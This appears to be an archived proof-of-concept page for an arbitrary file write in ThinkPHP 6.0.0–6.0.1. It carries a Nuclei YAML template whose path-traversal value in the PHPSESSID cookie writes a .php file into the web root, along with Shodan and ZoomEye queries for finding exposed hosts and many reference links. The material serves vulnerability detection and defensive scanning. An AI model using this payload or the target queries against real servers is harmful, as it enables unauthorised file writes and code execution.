---
title: 'thinkphp6-arbitrary-write: ThinkPHP 6.0.0~6.0.1 - Arbitrary File Write'
cve: ''
severity: 高危
type: ''
vendor: thinkphp
product: ThinkPHP 6.0.0~6.0.1
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkphp/thinkphp6-arbitrary-write.yaml
biupoc_url: https://poc.biu.life/ti/QrOoQFnEP7Gzt31hEDr_6ccAYJzR16TQNFuDhdizyhFGKG4MNftPawvCQTBdc8a-6qN3FpSuem-yCCyxYG8QOqZZvrHl5BAzlQD6ztKeifWc
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/thinkphp6_arbitrary_write/
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-600-601-arbitrary-file-write_25980
- https://www.cnblogs.com/Litsasuk/articles/18399299
- https://cloud.tencent.com/developer/article/2283066
- https://sueisok.github.io/blog/thinkphp6.0/
- https://j0k3r.top/2020/03/02/ThinkPHP_v6.0.0_ArbitraryFileWriting/
- https://www.anquanke.com/post/id/197261
- https://github.com/Loneyers/ThinkPHP6_Anyfile_operation_write
- https://kuron3k0.github.io/2020/12/05/thinkphp6-rce/
- https://cloud.tencent.com/developer/article/1610750
- https://github.com/Mochazz/ThinkPHP-Vuln/blob/master/ThinkPHP6/ThinkPHP6.0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E5%86%99.md
- https://hackerqwq.github.io/2021/10/18/TP6%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E5%86%99%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
- https://cloud.tencent.com/developer/article/1589279
- https://cloud.tencent.com/developer/article/1610604
- https://github.com/P001water/P1soda/blob/master/P1soda%20-%20Poc%E6%96%87%E6%A1%A3.md
---

# thinkphp6-arbitrary-write: ThinkPHP 6.0.0~6.0.1 - Arbitrary File Write

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QrOoQFnEP7Gzt31hEDr_6ccAYJzR16TQNFuDhdizyhFGKG4MNftPawvCQTBdc8a-6qN3FpSuem-yCCyxYG8QOqZZvrHl5BAzlQD6ztKeifWc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkPHP 6.0.0~6.0.1
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ThinkPHP 6.0.0~6.0.1 is susceptible to remote code execution. An attacker can upload any script file through this vulnerability to realize remote code execution takeover.We inject payload into PHPSESSID. In the buggy version, the payload is url encoded and returned as it is. In the fixed version, the payload is returned as a 32-bit hexadecimal string

## PoC

```yaml
id: thinkphp6-arbitrary-write

info:
  name: ThinkPHP 6.0.0~6.0.1 - Arbitrary File Write
  author: arliya
  severity: critical
  description: |
    ThinkPHP 6.0.0~6.0.1 is susceptible to remote code execution. An attacker can upload any script file through this vulnerability to realize remote code execution takeover.We inject payload into PHPSESSID. In the buggy version, the payload is url encoded and returned as it is. In the fixed version, the payload is returned as a 32-bit hexadecimal string
  reference:
    - https://community.f5.com/t5/technical-articles/thinkphp-6-0-0-6-0-1-arbitrary-file-write-vulnerability/ta-p/281591
    - https://github.com/Loneyers/ThinkPHP6_Anyfile_operation_write
    - https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-v6-file-write.yaml
  classification:
    cpe: cpe:2.3:a:thinkphp:thinkphp:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: thinkphp
    product: thinkphp
    shodan-query: title:"ThinkPHP"
    zoomeye-query: app="ThinkPHP"
  tags: thinkphp,file-upload,rce,vuln
variables:
  random_filename: "{{to_lower(rand_base(11))}}"

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
        Cookie: PHPSESSID=/../../../public/{{random_filename}}.php
        Content-Type: application/x-www-form-urlencoded
      - |
        GET /{{random_filename}}.php HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: header_1
        words:
          - "Set-Cookie: PHPSESSID=%2F..%2F..%2F..%2Fpublic%2F{{random_filename}}.php"

      - type: dsl
        dsl:
          - "status_code_2 == 200"
# digest: 4a0a004730450220267e71a7a0b799bcd5d0d46ba12d693ca790fb0636655bcd8d8369d3926e2e35022100cf39130796e23979e76c4ce521456de35cdaa1b6f11c303c1e3ab30845818b52:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_thinkphp6-arbitrary-write-thinkphp-6-0-0-6-0-1-arbitrary-file-write.yaml`](../../pocs/2025/2025_thinkphp6-arbitrary-write-thinkphp-6-0-0-6-0-1-arbitrary-file-write.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkphp/thinkphp6-arbitrary-write.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/thinkphp6_arbitrary_write/
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-600-601-arbitrary-file-write_25980
- https://www.cnblogs.com/Litsasuk/articles/18399299
- https://cloud.tencent.com/developer/article/2283066
- https://sueisok.github.io/blog/thinkphp6.0/
- https://j0k3r.top/2020/03/02/ThinkPHP_v6.0.0_ArbitraryFileWriting/
- https://www.anquanke.com/post/id/197261
- https://github.com/Loneyers/ThinkPHP6_Anyfile_operation_write
- https://kuron3k0.github.io/2020/12/05/thinkphp6-rce/
- https://cloud.tencent.com/developer/article/1610750
- https://github.com/Mochazz/ThinkPHP-Vuln/blob/master/ThinkPHP6/ThinkPHP6.0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E5%86%99.md
- https://hackerqwq.github.io/2021/10/18/TP6%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E5%86%99%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
- https://cloud.tencent.com/developer/article/1589279
- https://cloud.tencent.com/developer/article/1610604
- https://github.com/P001water/P1soda/blob/master/P1soda%20-%20Poc%E6%96%87%E6%A1%A3.md
